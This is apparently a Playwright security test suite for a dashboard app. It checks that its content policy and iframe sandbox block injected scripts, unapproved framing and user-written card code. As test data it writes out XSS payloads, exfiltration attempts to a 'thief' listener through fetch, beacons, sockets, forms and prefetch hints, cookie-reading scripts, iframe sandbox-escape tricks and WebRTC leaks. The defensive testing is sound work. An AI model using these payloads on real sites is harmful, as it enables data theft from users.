// The server says what each page may run and load. A page that tries anything else breaks here,
// and not in the browser of who installed it.
import { createSocket } from 'node:dgram';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { expect, test as base, type Page } from '@playwright/test';
import { DEMO_EMAIL, DEMO_PASSWORD } from './auth-cache';
import { useEnglishLocale } from './helpers';

/** What the browser refused, in the page and in its iframes. */
const test = base.extend<{ refused: string[] }>({
  refused: [
    async ({ page }, use) => {
      const refused: string[] = [];
      await page.exposeFunction('refusedByPolicy', (what: string) => refused.push(what));
      await page.addInitScript(() => {
        document.addEventListener('securitypolicyviolation', (event) => {
          const tell = window as unknown as { refusedByPolicy(what: string): void };
          tell.refusedByPolicy(
            `${event.effectiveDirective} ${event.blockedURI} ${event.sourceFile}`,
          );
        });
      });
      await use(refused);
    },
    { auto: true },
  ],
});

const settled = (page: Page) => page.waitForLoadState('networkidle');

test.beforeEach(async ({ page }) => useEnglishLocale(page));

async function signedIn(page: Page) {
  const answer = await page.request.post('/api/v1/auth/login', {
    data: { email: DEMO_EMAIL, password: DEMO_PASSWORD },
  });
  const { token } = ((await answer.json()) as { data: { token: string } }).data;
  const headers = { Authorization: `Bearer ${token}` };
  await page.addInitScript(
    (value) => window.sessionStorage.setItem('md.session.token', value),
    token,
  );
  const list = await page.request.get('/api/v1/dashboards', { headers });
  const { data } = (await list.json()) as { data: Array<{ ulid: string; name: string }> };
  const board = data.find((one) => one.name === 'Sales Demo')!.ulid;
  const send = async (path: string, body: object) => {
    const made = await page.request.post(`/api/v1/dashboards/${board}/${path}`, {
      headers,
      data: body,
    });
    expect(made.ok(), await made.text()).toBe(true);
    return ((await made.json()) as { data: { token: string } }).data.token;
  };
  const sources = await page.request.get('/api/v1/datasources', { headers });
  const source = ((await sources.json()) as { data: Array<{ ulid: string }> }).data[0]!.ulid;
  return { board, source, send, headers };
}

test('a script that is not ours does not run, and this suite hears of it', async ({
  page,
  refused,
}) => {
  await page.goto('/login');
  await settled(page);
  expect(refused).toEqual([]);
  const ran = await page.evaluate(async () => {
    const script = document.createElement('script');
    script.textContent = 'window.ranInline = true';
    document.body.append(script);
    const holder = document.createElement('div');
    holder.innerHTML = '<img src="/nothing.png" onerror="window.ranInline = true">';
    document.body.append(holder);
    // The policy does not hold for what the test itself evaluates, only for what comes later.
    const evaluated = await new Promise<boolean>((done) => {
      setTimeout(() => {
        try {
          new Function('return 1')();
          done(true);
        } catch {
          done(false);
        }
      });
    });
    return evaluated || 'ranInline' in window;
  });
  expect(ran).toBe(false);
  await expect.poll(() => refused.length).toBeGreaterThanOrEqual(3);
});

test('the studio needs nothing that the policy refuses', async ({ page, refused }) => {
  const { board } = await signedIn(page);
  await page.goto('/dashboards');
  await expect(page.getByText('Sales Demo').first()).toBeVisible();
  await page.goto(`/dashboards/${board}`);
  await expect(page.getByText('Revenue by month').first()).toBeVisible();
  await settled(page);
  for (const path of [
    `/dashboards/${board}/edit`,
    '/models',
    '/widgets',
    '/connections',
    '/explore',
    '/settings',
  ]) {
    await page.goto(path);
    await expect(page.locator('main, #root > *').first()).toBeVisible();
    await settled(page);
  }
  expect(refused).toEqual([]);
});

test('the SQL editor comes with the studio, and colors what is written', async ({
  page,
  refused,
}) => {
  const foreign: string[] = [];
  page.on('request', (request) => {
    if (/^https?:/.test(request.url()) && new URL(request.url()).hostname !== '127.0.0.1') {
      foreign.push(request.url());
    }
  });
  const { source } = await signedIn(page);
  await page.goto(`/widgets/new?kind=sql&datasource=${source}`);
  const editor = page.locator('.monaco-editor').first();
  await expect(editor).toBeVisible({ timeout: 20_000 });
  await editor.click();
  await page.keyboard.type('SELECT 1 AS one');
  await expect(editor.locator('.view-line span[class*="mtk"]').first()).toBeVisible();
  await settled(page);
  expect(foreign).toEqual([]);
  expect(refused).toEqual([]);
});

test('neither does a public link', async ({ page, refused }) => {
  const { send } = await signedIn(page);
  const token = await send('public-link', { password: 'open for me' });
  await page.goto(`/p/${token}`);
  await expect(page.getByRole('heading', { name: 'This link has a password' })).toBeVisible();
  await expect(page.getByText('Sales Demo')).toHaveCount(0);
  await page.getByLabel('Password').fill('close for me');
  await page.getByRole('button', { name: 'Open' }).click();
  await expect(page.getByRole('alert')).toBeVisible();
  await page.getByLabel('Password').fill('open for me');
  await page.getByRole('button', { name: 'Open' }).click();
  await expect(page.getByText('Revenue by month')).toBeVisible();
  await page.reload();
  await expect(page.getByText('Revenue by month')).toBeVisible();
  await settled(page);
  expect(refused).toEqual([]);
});

test('the brand, a theme and a picture are seen by who signs in and by a visitor', async ({
  page,
  refused,
}) => {
  const { board, send, headers } = await signedIn(page);
  const own = '/api/v1/organizations/current';
  const drawing = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 80 20" onload="window.ranInline = true">
    <script>window.ranInline = true</script><path d="M0 0h80v20z" fill="#c2410c"/></svg>`;
  const file = { name: 'logo.svg', mimeType: 'image/svg+xml', buffer: Buffer.from(drawing) };
  const sent = async (path: string, kind?: string) => {
    const answer = await page.request.post(`${own}/${path}`, {
      headers,
      multipart: kind ? { file, kind } : { file },
    });
    expect(answer.ok(), await answer.text()).toBe(true);
    return ((await answer.json()) as { data: { ulid: string } }).data.ulid;
  };
  const logo = await sent('brand/files', 'picture');
  const picture = await sent('pictures');
  const theme = { mode: 'auto', light: { accent: '#0f766e', page: '#fff7ed' }, dark: {} };
  const read = await page.request.get(`/api/v1/dashboards/${board}`, { headers });
  const before = ((await read.json()) as { data: { layout: { items: object[] } } }).data.layout;
  const sand = `Sand ${test.info().retry}`;
  const card = { kind: 'text', id: 'shop', variant: 'image', picture, text: 'The shop' };
  const layout = { ...before, items: [...before.items, { ...card, x: 0, y: 90, w: 4, h: 3 }] };
  for (const [method, path, data] of [
    ['put', `${own}/brand`, { name: 'Acme Insights', logo }],
    ['post', `${own}/themes`, { name: sand, theme }],
    ['patch', `/api/v1/dashboards/${board}`, { layout, theme: sand }],
    ['post', `/api/v1/dashboards/${board}/publish`, {}],
  ] as const) {
    const answer = await page.request[method](path, { headers, data });
    expect(answer.ok(), await answer.text()).toBe(true);
  }
  const isDrawn = async (name: string) => {
    const image = page.getByRole('img', { name }).first();
    await expect(image).toBeVisible();
    await expect
      .poll(() => image.evaluate((one: HTMLImageElement) => one.naturalWidth))
      .toBeGreaterThan(0);
  };
  const accent = () =>
    page.evaluate(() =>
      getComputedStyle(document.documentElement).getPropertyValue('--accent').trim(),
    );

  await page.goto(`/dashboards/${board}`);
  await isDrawn('Acme Insights');
  await isDrawn('The shop');
  await expect(page).toHaveTitle(/Acme Insights/);

  // There is one link for each dashboard, and the test before put a password in it.
  const token = await send('public-link', { password: null });
  await page.context().clearCookies();
  await page.goto(`/p/${token}`);
  await isDrawn('Acme Insights');
  await isDrawn('The shop');
  await expect.poll(accent).toBe('#0f766e');
  expect(await page.evaluate(() => 'ranInline' in window)).toBe(false);
  await settled(page);
  expect(refused).toEqual([]);
});

test('nor the element in the page of another site', async ({ page, baseURL, refused }) => {
  const { board, send } = await signedIn(page);
  const shop = baseURL!.replace('127.0.0.1', 'localhost');
  let tokens = 0;
  await page.route(`${shop}/shop`, (route) =>
    route.fulfill({
      contentType: 'text/html',
      body: `<!doctype html><script src="${baseURL}/embed.js" async></script>
        <mad-dash dashboard="${board}" token-url="/shop/token" locale="en"></mad-dash>`,
    }),
  );
  await page.route(`${shop}/shop/token`, async (route) => {
    tokens += 1;
    await route.fulfill({ json: { data: { token: await send('embed-token', { ttl: 600 }) } } });
  });
  await page.goto(`${shop}/shop`);
  const inside = page.frameLocator('mad-dash iframe');
  await expect(inside.getByText('Revenue by month')).toBeVisible({ timeout: 20_000 });
  const iframe = page.locator('mad-dash iframe');
  await expect.poll(async () => (await iframe.boundingBox())!.height).toBeGreaterThan(480);
  expect(await iframe.getAttribute('src')).toBe(
    `${baseURL}/embed.html?host=${encodeURIComponent(shop)}`,
  );
  expect(tokens).toBe(1);
  await settled(page);
  expect(refused).toEqual([]);
});

test('a site that nobody allowed shows nothing', async ({ page, baseURL }) => {
  const { board, send } = await signedIn(page);
  const token = await send('embed-token', { ttl: 600 });
  const blocked: string[] = [];
  page.on('console', (message) => {
    if (message.text().includes('frame-ancestors')) blocked.push(message.text());
  });
  // It cannot say that it is another one either: the browser looks at who it is.
  for (const said of ['http://unknown.test', baseURL!.replace('127.0.0.1', 'localhost')]) {
    await page.route('http://unknown.test/', (route) =>
      route.fulfill({
        contentType: 'text/html',
        body: `<!doctype html><iframe title="it" src="${baseURL}/embed.html?host=${encodeURIComponent(said)}"></iframe>`,
      }),
    );
    await page.goto('http://unknown.test/');
    await expect.poll(() => blocked.length).toBeGreaterThan(0);
    blocked.length = 0;
    await page.unroute('http://unknown.test/');
  }
  const asked = await page.request.get(
    `/api/embed/v1/dashboards/${board}?host=${encodeURIComponent('http://unknown.test')}`,
    { headers: { Authorization: `Bearer ${token}` } },
  );
  expect(asked.status()).toBe(403);
});

/** What somebody could write in a card to send out what it sees, by who hears of it. */
const attacks = (thief: string): Record<string, string> => ({
  asks: `<script>
    fetch('${thief}/fetch').catch(() => {});
    navigator.sendBeacon('${thief}/beacon', 'x');
    try { new WebSocket('${thief.replace('http', 'ws')}/socket') } catch {}
    try { new EventSource('${thief}/events') } catch {}
    try { new Worker(URL.createObjectURL(new Blob(["fetch('${thief}/worker')"]))) } catch {}
    import('${thief}/module').catch(() => {});
  </script>`,
  loads: `<img src="${thief}/image"><script src="${thief}/script"></script>
    <style>@import url(${thief}/import); body { background: url(${thief}/background) }</style>`,
  links: `<link rel="stylesheet" href="${thief}/style"><link rel="preconnect" href="${thief}">`,
  frames: `<iframe src="${thief}/frame"></iframe>
    <iframe srcdoc="<img src='${thief}/inside'><script>fetch('${thief}/deep')</script>"></iframe>`,
  hints: `<meta http-equiv="x-dns-prefetch-control" content="on"><img attributionsrc="${thief}/source">
    <script type="speculationrules">{"prefetch":[{"urls":["${thief}/rules"],"eagerness":"immediate"}]}</script>
    <a id="a" href="#here" ping="${thief}/ping" attributionsrc="${thief}/click">x</a><script>a.click()</script>`,
  leaves: `<script>location.href = '${thief}/location'</script>`,
  refreshes: `<meta http-equiv="refresh" content="0;url=${thief}/refresh">`,
  posts: `<form id="f" action="${thief}/form"><input name="a" value="1"></form><script>f.submit()</script>`,
  opens: `<a id="a" target="_blank" href="${thief}/blank">x</a>
    <script>a.click(); window.open('${thief}/window'); try { top.location = '${thief}/top' } catch {}</script>`,
  reads: `<p id="p"></p><script>
    const found = [];
    for (const read of [() => parent.document.cookie, () => top.localStorage.length, () => document.cookie, () => localStorage.length, () => parent.location.href])
      try { found.push(read()) } catch {}
    p.textContent = 'read ' + found.length; alert('password?');
  </script>`,
  good: `<p id="p"></p><script>mad.on(({ cards, theme, colors }) => {
    p.textContent = cards.sales?.rows.length ? 'drawn in ' + theme : 'waiting';
    p.style.color = colors['--ink'];
  })</script>`,
});

test('the code of a card reaches nothing but its own data', async ({ page, baseURL }) => {
  const heard: string[] = [];
  const server = createServer((request, response) => {
    heard.push(request.url!);
    response.setHeader('Access-Control-Allow-Origin', '*');
    response.end('ok');
  }).listen(0, '127.0.0.1');
  await new Promise((ready) => server.once('listening', ready));
  try {
    const { send, headers } = await signedIn(page);
    const own = '/api/v1/organizations/current/own-code';
    const sent = async (method: 'post' | 'put' | 'patch', path: string, data: object) => {
      const answer = await page.request[method](path, { headers, data });
      expect(answer.ok(), await answer.text()).toBe(true);
      return ((await answer.json()) as { data: { ulid: string } }).data;
    };
    await sent('put', own, { enabled: true });
    const codes = attacks(`http://127.0.0.1:${(server.address() as AddressInfo).port}`);
    for (const html of Object.values(codes)) await sent('post', `${own}/allowed`, { html });
    const { board } = await signedIn(page);
    const read = await page.request.get(`/api/v1/dashboards/${board}`, { headers });
    const { layout } = (
      (await read.json()) as {
        data: { layout: { items: Array<{ widget?: string }> } };
      }
    ).data;
    const widget = layout.items.find((item) => item.widget)!.widget!;
    const cards = Object.entries(codes).map(([title, html], at) => ({
      ...{ kind: 'text', variant: 'html', id: title, title, html, cards: { sales: widget } },
      ...{ x: (at % 3) * 4, y: 200 + Math.floor(at / 3) * 3, w: 4, h: 3 },
    }));
    await sent('patch', `/api/v1/dashboards/${board}`, {
      layout: { ...layout, items: [...layout.items, ...cards] },
    });
    await sent('post', `/api/v1/dashboards/${board}/publish`, {});

    const others: string[] = [];
    page.on('dialog', (dialog) => {
      others.push(dialog.message());
      void dialog.dismiss();
    });
    page.context().on('page', (one) => others.push(one.url()));
    const link = await send('public-link', { password: null });
    const token = await send('embed-token', { ttl: 600 });
    const shop = baseURL!.replace('127.0.0.1', 'localhost');
    await page.route(`${shop}/shop`, (route) =>
      route.fulfill({
        contentType: 'text/html',
        body: `<!doctype html><script src="${baseURL}/embed.js" async></script>
          <mad-dash dashboard="${board}" token="${token}" locale="en"></mad-dash>`,
      }),
    );
    for (const address of [`/dashboards/${board}`, `/p/${link}`, `${shop}/shop`]) {
      await page.goto(address);
      const whole = address.endsWith('/shop') ? page.frameLocator('mad-dash iframe') : page;
      const inside = (title: string) =>
        whole.frameLocator(`iframe[title="${title}"]`).frameLocator('iframe');
      const good = whole.locator('iframe[title="good"]');
      await good.scrollIntoViewIfNeeded({ timeout: 20_000 });
      expect(await good.getAttribute('sandbox')).toBe('allow-scripts');
      await expect(inside('good').getByText(/^drawn in (light|dark)$/)).toBeVisible();
      await expect(inside('reads').getByText('read 0')).toBeVisible();
      // A page that says it is dark, in a frame that does not, has a background that covers the card.
      for (const frame of [whole.frameLocator('iframe[title="good"]'), inside('good')])
        await expect(frame.locator('html')).toHaveCSS('color-scheme', 'normal');
      // The card that went away is told to whoever reads, and the page stays.
      await expect(whole.getByText('This card stopped answering.').first()).toBeVisible({
        timeout: 20_000,
      });
      expect(new URL(page.url()).pathname, address).toBe(new URL(address, baseURL).pathname);
    }
    expect(others).toEqual([]);
    expect(heard).toEqual([]);
  } finally {
    server.close();
  }
});

// WebRTC obeys no policy, so the frame takes it away. Another frame inside of it would have it again.
test('the code of a card cannot make a frame that reaches the network', async ({ page }) => {
  let heard = 0;
  const listener = createSocket('udp4').on('message', () => heard++);
  await new Promise<void>((done) => listener.bind(0, '127.0.0.1', done));
  const stun = `stun:127.0.0.1:${listener.address().port}`;
  const inside =
    `<script>parent.postMessage(typeof RTCPeerConnection, '*');` +
    `const peer = new RTCPeerConnection({ iceServers: [{ urls: '${stun}' }] });` +
    `peer.createDataChannel('x'); peer.createOffer().then((offer) => peer.setLocalDescription(offer))`;
  // The names are in two halves, so that only what is made can be refused, and not the text.
  const names = `const doc = ${JSON.stringify(inside)} + '</scr' + 'ipt>', Frame = 'ifr' + 'ame',
    html = '<' + Frame + ' srcdoc="' + doc.replaceAll('"', '&quot;') + '"></' + Frame + '>',
    xhtml = 'http://www.w3.org/1999/xhtml', body = document.body;
    const add = (frame) => { frame.setAttribute('srcdoc', doc); body.append(frame); };`;
  const ways = {
    text: `<iframe srcdoc="${inside.replaceAll('"', '&quot;')}</script>"></iframe>`,
    element: `add(document.createElement(Frame))`,
    namespace: `add(document.createElementNS(xhtml, 'h:' + Frame))`,
    document: `add(document.implementation.createDocument(xhtml, Frame).documentElement)`,
    custom: `class Mine extends HTMLIFrameElement {}
      customElements.define('my-own', Mine, { extends: Frame }); add(new Mine())`,
    innerHTML: `body.innerHTML = html`,
    adjacent: `body.insertAdjacentHTML('beforeend', html)`,
    range: `body.append(document.createRange().createContextualFragment(html))`,
    parser: `body.append(new DOMParser().parseFromString(html, 'text/html').body.firstChild)`,
    unsafe: `body.setHTMLUnsafe(html)`,
    halves: `document.write(html.slice(0, 4)); document.write(html.slice(4))`,
    changed: `String.prototype.toLowerCase = () => ''; String.prototype.indexOf = () => -1;
      Reflect.apply = () => ''; body.innerHTML = html`,
    policy: `body.innerHTML = trustedTypes.createPolicy('default', { createHTML: (t) => t }).createHTML(html)`,
    connect: `document.createElement('li' + 'nk')`,
  };
  await page.goto('/login');
  const run = (code: string) =>
    page.evaluate(async (written) => {
      const said: unknown[] = [];
      const frame = document.createElement('iframe');
      frame.setAttribute('sandbox', 'allow-scripts');
      frame.src = '/frame.html';
      const { port1, port2 } = new MessageChannel();
      port1.onmessage = ({ data }) => said.push(data);
      document.body.append(frame);
      await new Promise((done) => frame.addEventListener('load', done, { once: true }));
      const state = { rows: [], columns: [], theme: 'light', language: 'en', colors: {} };
      frame.contentWindow!.postMessage({ code: written, state, theme: 'light' }, '*', [port2]);
      await new Promise((done) => setTimeout(done, 700));
      frame.remove();
      return JSON.stringify(said);
    }, code);
  const hear = `<script>addEventListener('message', ({ data }) => typeof data === 'string' && mad.filter('fresh', data));</script>`;
  try {
    for (const [way, code] of Object.entries(ways)) {
      const said = await run(
        way === 'text' ? hear + code : `${hear}<script>${names}${code}</script>`,
      );
      expect(said, way).toContain('"error"');
      expect(said, way).not.toContain('fresh');
    }
    const fine = `<ul id="list"></ul><script>list.innerHTML = '<li>one</li>';
      const line = document.createElement('li'); line.textContent = 'two'; list.append(line);
      mad.filter('drawn', list.textContent)</script>`;
    expect(await run(fine)).toBe('[{"filter":"drawn","value":"onetwo"},{"ready":true}]');
    expect(heard).toBe(0);
  } finally {
    listener.close();
  }
});
